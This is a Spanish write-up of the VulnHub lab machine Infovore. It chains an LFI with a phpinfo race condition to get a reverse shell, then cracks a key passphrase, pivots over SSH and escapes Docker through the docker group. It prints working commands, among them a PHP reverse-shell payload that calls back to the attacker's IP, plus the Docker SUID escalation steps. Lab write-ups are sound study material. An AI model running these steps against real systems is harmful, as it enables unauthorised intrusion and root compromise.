# Infovore — VulnHub

<img src="../../img/writeups/vulnhub-infovore.svg" width="100%" alt="Infovore">

**Dificultad:** Media (easy-intermediate) | **SO:** Linux (Debian 8) | **Fecha:** 2026-12-08 | **Autor:** krinoxx | **Plataforma:** [VulnHub (@theart42 & @4nqr34z)](https://www.vulnhub.com/entry/infovore-1,496/)

Máquina que, como dice su propia descripción, enseña a *explotar funciones de PHP de apariencia inocente y a administradores de sistemas vagos*. El nombre lo dice todo: **Infovore** ("devorador de información"). La cadena arranca con un **LFI** y un `info.php` (phpinfo) expuesto que, combinados, permiten la clásica **race condition LFI + phpinfo** para colar una webshell en un fichero temporal. A partir de ahí: reverse shell como `www-data` dentro de un **contenedor Docker**, crackeo de la passphrase de una clave DSA olvidada, salto al host por SSH y, finalmente, escalada a root abusando del **grupo `docker`**.

---

## Índice

- [Reconocimiento](#reconocimiento)
- [Enumeración web](#enumeración-web)
  - [LFI en el parámetro `filename`](#lfi-en-el-parámetro-filename)
  - [phpinfo expuesto](#phpinfo-expuesto)
- [Acceso inicial](#acceso-inicial)
  - [Race condition LFI + phpinfo](#race-condition-lfi--phpinfo)
  - [Reverse shell como www-data](#reverse-shell-como-www-data)
- [Escalada de privilegios](#escalada-de-privilegios)
  - [Las claves olvidadas: de www-data a root (en el contenedor)](#las-claves-olvidadas-de-www-data-a-root-en-el-contenedor)
  - [Salto al host por SSH](#salto-al-host-por-ssh)
  - [Escape de Docker: del grupo docker a root](#escape-de-docker-del-grupo-docker-a-root)
- [Lecciones aprendidas](#lecciones-aprendidas)
  - [Desde el punto de vista del atacante](#desde-el-punto-de-vista-del-atacante)
  - [Desde el punto de vista del defensor](#desde-el-punto-de-vista-del-defensor)

---

## Reconocimiento

La propia consola de la VM ya me da la IP objetivo: `192.168.1.87` (`infovore`, Debian GNU/Linux 8). Mi equipo atacante es `192.168.1.172`.

#### Captura 01 — Banner de la máquina con IP y hostname

<img src="capturas/01-banner.png" width="100%">

Confirmo conectividad con un ping; el `ttl=64` apunta a un sistema Linux.

```bash
ping -c 1 192.168.1.87
```

#### Captura 02 — Ping al objetivo

<img src="capturas/02-ping.png" width="100%">

Lanzo scripts por defecto y detección de versiones. Tras un escaneo completo solo hay **un puerto abierto**, el **80/tcp**:

```bash
nmap -sCV -p80 192.168.1.87 -oN targeted
```

#### Captura 03 — nmap: Apache 2.4.38 en el puerto 80

<img src="capturas/03-nmap.png" width="100%">

Corre **Apache httpd 2.4.38 (Debian)** y el título de la página es *"Include me ..."* — una pista más que evidente de que el camino va a ser una **inclusión de ficheros**. Con `http-enum` aparece un fichero muy jugoso:

```bash
nmap --script http-enum -p80 192.168.1.87 -oN webScan
```

#### Captura 04 — http-enum delata /info.php

<img src="capturas/04-http-enum.png" width="100%">

`whatweb` confirma el stack: Apache 2.4.38, **PHP 7.4.7**, Bootstrap y jQuery.

```bash
whatweb http://192.168.1.87
```

#### Captura 05 — whatweb: PHP 7.4.7

<img src="capturas/05-whatweb.png" width="100%">

---

## Enumeración web

La web es una plantilla de Bootstrap ("One Page Wonder"), sin funcionalidad real aparente. Lo interesante no se ve: está en el nombre de la pestaña, *"Include me ..."*.

#### Captura 06 — Web principal (plantilla Bootstrap)

<img src="capturas/06-web.png" width="100%">

### LFI en el parámetro `filename`

Con el título gritando "inclúyeme", fuzeo parámetros GET sobre `index.php` buscando el que carga ficheros. Uso `ffuf` apuntando a `/etc/passwd` y filtro por número de líneas para quedarme solo con la respuesta distinta:

```bash
ffuf -c -t 200 -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt \
  -u "http://192.168.1.87/index.php?FUZZ=/etc/passwd" -fl 137
```

#### Captura 07 — ffuf descubre el parámetro `filename`

<img src="capturas/08-ffuf-filename.png" width="100%">

El parámetro es **`filename`**. Lo confirmo en el navegador leyendo `/etc/passwd`:

```
http://192.168.1.87/index.php?filename=/etc/passwd
```

#### Captura 08 — LFI confirmado: lectura de /etc/passwd

<img src="capturas/09-lfi-passwd.png" width="100%">

### phpinfo expuesto

El `/info.php` que delató `http-enum` es un **phpinfo()** completo (PHP 7.4.7). Esto, que parece inofensivo, es la segunda mitad del exploit: un phpinfo revela el nombre del fichero temporal que PHP crea en cada subida de archivos (`$_FILES[...]['tmp_name']`).

#### Captura 09 — info.php: phpinfo() de PHP 7.4.7

<img src="capturas/07-infophp.png" width="100%">

---

## Acceso inicial

### Race condition LFI + phpinfo

El problema del LFI es que PHP borra los ficheros subidos en cuanto termina la petición, así que no puedo subir una webshell y luego incluirla con calma. Pero hay un truco clásico (documentado en PayloadsAllTheThings): si **subo un fichero a `info.php`**, su phpinfo me devuelve el `tmp_name` aleatorio del fichero temporal; si gano la **carrera** incluyéndolo con el LFI antes de que PHP lo borre, consigo ejecución.

Primero valido el mecanismo manualmente con Burp. Envío una subida a `info.php` y, efectivamente, el phpinfo refleja el `tmp_name` (`/tmp/phpXXXXXX`):

#### Captura 10 — Subida a info.php: phpinfo revela el tmp_name

<img src="capturas/10-burp-upload.png" width="100%">

Intento incluir a mano un `cmd.php` subido a `/tmp/php...` vía el LFI:

```
http://192.168.1.87/index.php?filename=/tmp/phpElGXO5/cmd.php
```

#### Captura 11 — Intento de inclusión del fichero temporal

<img src="capturas/11-lfi-tmp.png" width="100%">

#### Captura 12 — view-source del resultado (ventana de carrera muy estrecha)

<img src="capturas/12-viewsource.png" width="100%">

Ganar la carrera a mano es inviable: el fichero desaparece en milisegundos. Preparo el payload real — una webshell/reverse shell dentro del fichero que subo. Pruebo primero con un `echo` para tener clara la mecánica:

#### Captura 13 — Prueba en Burp con una webshell mínima

<img src="capturas/13-burp-echo.png" width="100%">

Y luego el payload definitivo, una reverse shell directa en el campo del fichero:

```php
<?php system("bash -c 'bash -i >& /dev/tcp/192.168.1.172/443 0>&1'"); ?>
```

#### Captura 14 — Payload de reverse shell en la subida

<img src="capturas/14-burp-revshell.png" width="100%">

### Reverse shell como www-data

Para automatizar la carrera uso el script `phpinfolfi.py` de **PayloadsAllTheThings**, pensado exactamente para este escenario (LFI + phpinfo):

```bash
wget https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/File%20Inclusion/Files/phpinfolfi.py
```

#### Captura 15 — Descarga de phpinfolfi.py

<img src="capturas/15-wget-phpinfolfi.png" width="100%">

```bash
python2.7 phpinfolfi.py       # muestra el uso: host [port] [threads]
```

#### Captura 16 — Uso del script

<img src="capturas/16-phpinfolfi-uso.png" width="100%">

Edito el script para dos cosas: meter mi **payload de reverse shell** y adaptar la **URL del LFI** (`index.php?filename=%s`) al parámetro real de esta máquina.

#### Captura 17 — Payload de reverse shell dentro del exploit

<img src="capturas/17-editar-payload.png" width="100%">

#### Captura 18 — Estructura del exploit (petición de subida + petición LFI)

<img src="capturas/18-estructura-exploit.png" width="100%">

Con un listener en el 443, lanzo el exploit. Tras localizar el offset del `tmp_name` y lanzar el pool de hilos, gana la carrera y cae la shell:

```bash
nc -nlvp 443
python2.7 phpinfolfi.py 192.168.1.87 80
```

#### Captura 19 — Shell como www-data recibida en el listener

<img src="capturas/19-shell-wwwdata.png" width="100%">

Estabilizo la TTY para trabajar cómodo:

```bash
script /dev/null -c bash
# Ctrl+Z
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 38 columns 171
```

#### Captura 20 — Tratamiento de la TTY

<img src="capturas/20-tty.png" width="100%">

#### Captura 21 — Variables de entorno de la shell

<img src="capturas/21-term.png" width="100%">

---

## Escalada de privilegios

### Las claves olvidadas: de www-data a root (en el contenedor)

Un vistazo al `webroot` y al hostname revela algo importante: el hostname es una cadena hexadecimal (`e71b67461f6c`) y la IP interna es `172.x` — **estoy dentro de un contenedor Docker**.

```bash
ls
hostname
hostname -I
```

#### Captura 22 — Contenido del webroot

<img src="capturas/22-ls-webroot.png" width="100%">

#### Captura 23 — Hostname tipo contenedor e IP 172.x (Docker)

<img src="capturas/23-hostname.png" width="100%">

Lanzo **linpeas** para automatizar la enumeración. Entre los *"Other Interesting Files"* aparece un fichero muy sospechoso en la raíz: **`/.oldkeys.tgz`** (un backup oculto de claves).

```bash
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

#### Captura 24 — linpeas: /.oldkeys.tgz en la raíz

<img src="capturas/24-linpeas.png" width="100%">

Copio el backup a `/tmp` y lo descomprimo:

```bash
cp /.oldkeys.tgz /tmp/
```

#### Captura 25 — Copia de .oldkeys.tgz a /tmp

<img src="capturas/25-oldkeys-cp.png" width="100%">

```bash
mv .oldkeys.tgz oldkeys.tgz
tar -xf oldkeys.tgz
file *
```

Dentro hay un par de claves: **`root`** (clave privada DSA en formato PEM) y **`root.pub`** (clave pública DSA OpenSSH).

#### Captura 26 — Extracción del backup: claves root / root.pub

<img src="capturas/26-extraer-oldkeys.png" width="100%">

La clave privada está **cifrada con passphrase** (`Proc-Type: 4,ENCRYPTED`). La guardo como `id_rsa`:

#### Captura 27 — Clave DSA privada cifrada

<img src="capturas/27-clave-dsa.png" width="100%">

Convierto la clave a formato John y le lanzo rockyou:

```bash
ssh2john id_rsa > hash.txt
```

#### Captura 28 — ssh2john genera el hash

<img src="capturas/28-ssh2john.png" width="100%">

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

John revela la passphrase: **`choclate93`**.

#### Captura 29 — John crackea la passphrase

<img src="capturas/29-john-crack.png" width="100%">

Pruebo a usar la clave para conectar a la IP del host del contenedor (`192.168.150.1`), pero por SSH no entra directamente:

#### Captura 30 — Intento de SSH con la clave

<img src="capturas/30-ssh-fail.png" width="100%">

Así que reutilizo la passphrase recuperada como **contraseña del usuario `root`** del propio contenedor — y funciona:

```bash
su root        # choclate93
```

#### Captura 31 — su root dentro del contenedor

<img src="capturas/31-su-root.png" width="100%">

En `/root` me espera la primera flag:

```bash
cd /root && cat root.txt
# FLAG{Congrats_on_owning_phpinfo_hope_you_enjoyed_it}
```

#### Captura 32 — Flag de root (dentro del contenedor)

<img src="capturas/32-flag-root-docker.png" width="100%">

### Salto al host por SSH

Ya como root **dentro del contenedor**, reviso su `/root/.ssh`. Hay otra clave privada (`id_rsa`, esta vez RSA) y una pública:

#### Captura 33 — /root con directorio .ssh

<img src="capturas/33-root-home.png" width="100%">

#### Captura 34 — Clave privada RSA en /root/.ssh

<img src="capturas/34-id-rsa-root.png" width="100%">

La clave pública delata su destino: el comentario es **`admin@192.168.150.1`** (el host que aloja el Docker). Uso la clave para saltar del contenedor al host como `admin`:

```bash
cat id_rsa.pub        # ... admin@192.168.150.1
ssh admin@192.168.150.1
```

#### Captura 35 — SSH al host como admin con la clave de root

<img src="capturas/35-ssh-admin.png" width="100%">

Ya en el host (`admin@infovore`), cojo la segunda flag y compruebo mis grupos. El detalle clave: **`admin` pertenece al grupo `docker`**.

```bash
cat admin.txt
# FLAG{Escaped_from_D0ck3r}
id
# uid=1000(admin) ... groups=1000(admin),999(docker)
```

#### Captura 36 — Flag de admin y pertenencia al grupo docker

<img src="capturas/36-flag-admin.png" width="100%">

### Escape de Docker: del grupo docker a root

Un usuario en el grupo `docker` es, de facto, root en la máquina: puede montar el sistema de ficheros del host dentro de un contenedor y modificarlo con privilegios de root. Confirmo las interfaces Docker del host y monto el ataque.

#### Captura 37 — Interfaces de red del host (docker0, bridge)

<img src="capturas/37-docker-group.png" width="100%">

Arranco un contenedor con **`/` del host montado** en `/mnt/root`, entro en él y le pongo el bit **SUID** a `/bin/bash` del host:

```bash
docker images
docker run -dit -v /:/mnt/root --name privesc theart42/infovore
docker exec -it privesc bash
# dentro del contenedor:
cd /mnt/root/bin
chmod u+s bash
exit
```

De vuelta en el host como `admin`, el `/bin/bash` ya tiene SUID root, así que `bash -p` me da shell de root y la flag final:

```bash
bash -p
cd /root && cat root.txt
# FLAG{And_now_You_are_done}
```

#### Captura 38 — Escape de Docker vía SUID y flag final de root

<img src="capturas/38-docker-privesc.png" width="100%">

Máquina completada: de recon a **root del host** encadenando LFI → race condition LFI+phpinfo → reverse shell en Docker → crackeo de clave DSA → reutilización de credenciales → SSH con clave privada → abuso del grupo `docker`.

---

## Lecciones aprendidas

### Desde el punto de vista del atacante

- **Las pistas están a la vista.** El título de la pestaña (*"Include me ..."*) y un `info.php` expuesto eran, literalmente, las dos mitades del exploit. Leer siempre títulos, comentarios y ficheros "informativos".
- **Un LFI sin subida de ficheros útil no es un callejón sin salida.** La técnica **LFI + phpinfo** convierte un phpinfo (aparentemente inofensivo) en RCE: phpinfo filtra el `tmp_name` de la subida y, ganando la carrera, se incluye el temporal antes de que PHP lo borre. Herramientas como `phpinfolfi.py` automatizan esa race condition.
- **Enumerar el entorno antes de escalar.** Un hostname hexadecimal y una IP `172.x` cantan "estás en un contenedor": eso cambia por completo la estrategia de escalada.
- **Los backups olvidados son oro.** Un `.oldkeys.tgz` oculto en `/` contenía la clave que abrió el siguiente peldaño. linpeas lo detectó entre los ficheros interesantes.
- **Las credenciales se reutilizan.** La passphrase de la clave DSA (`choclate93`) era también la contraseña de `root` del contenedor. Siempre probar lo encontrado contra `su`/SSH.
- **El grupo `docker` = root.** Pertenecer al grupo `docker` permite montar `/` del host en un contenedor y manipularlo como root (aquí, poniendo SUID a `/bin/bash`). Es una escalada directa y conocida.

### Desde el punto de vista del defensor

- **No exponer `phpinfo()` en producción.** Un `info.php` accesible filtra configuración, rutas y, en combinación con un LFI, habilita RCE. Eliminarlo del webroot.
- **Validar las inclusiones de ficheros.** El parámetro `filename` debe restringirse a una lista blanca; nunca aceptar rutas arbitrarias del usuario. Deshabilitar `allow_url_include` y limitar `open_basedir`.
- **No dejar backups de claves accesibles.** Un `.tgz` con claves privadas en la raíz del sistema (y legible por `www-data`) es un regalo. Los secretos no van dentro del contenedor ni en rutas servibles.
- **Passphrases y contraseñas fuertes y únicas.** Una passphrase de diccionario (`choclate93`) cae en segundos con rockyou, y reutilizarla como contraseña de root multiplica el daño.
- **No montar claves privadas del host dentro de contenedores.** La clave de `root` del contenedor daba acceso SSH al host; el contenedor nunca debería poder alcanzar credenciales del anfitrión.
- **Tratar el grupo `docker` como acceso root.** No añadir usuarios al grupo `docker` salvo que se asuma que son administradores; usar *rootless Docker* o controles de acceso (sudo granular) para el despliegue de contenedores.

---

*Writeup educativo en entorno controlado.*
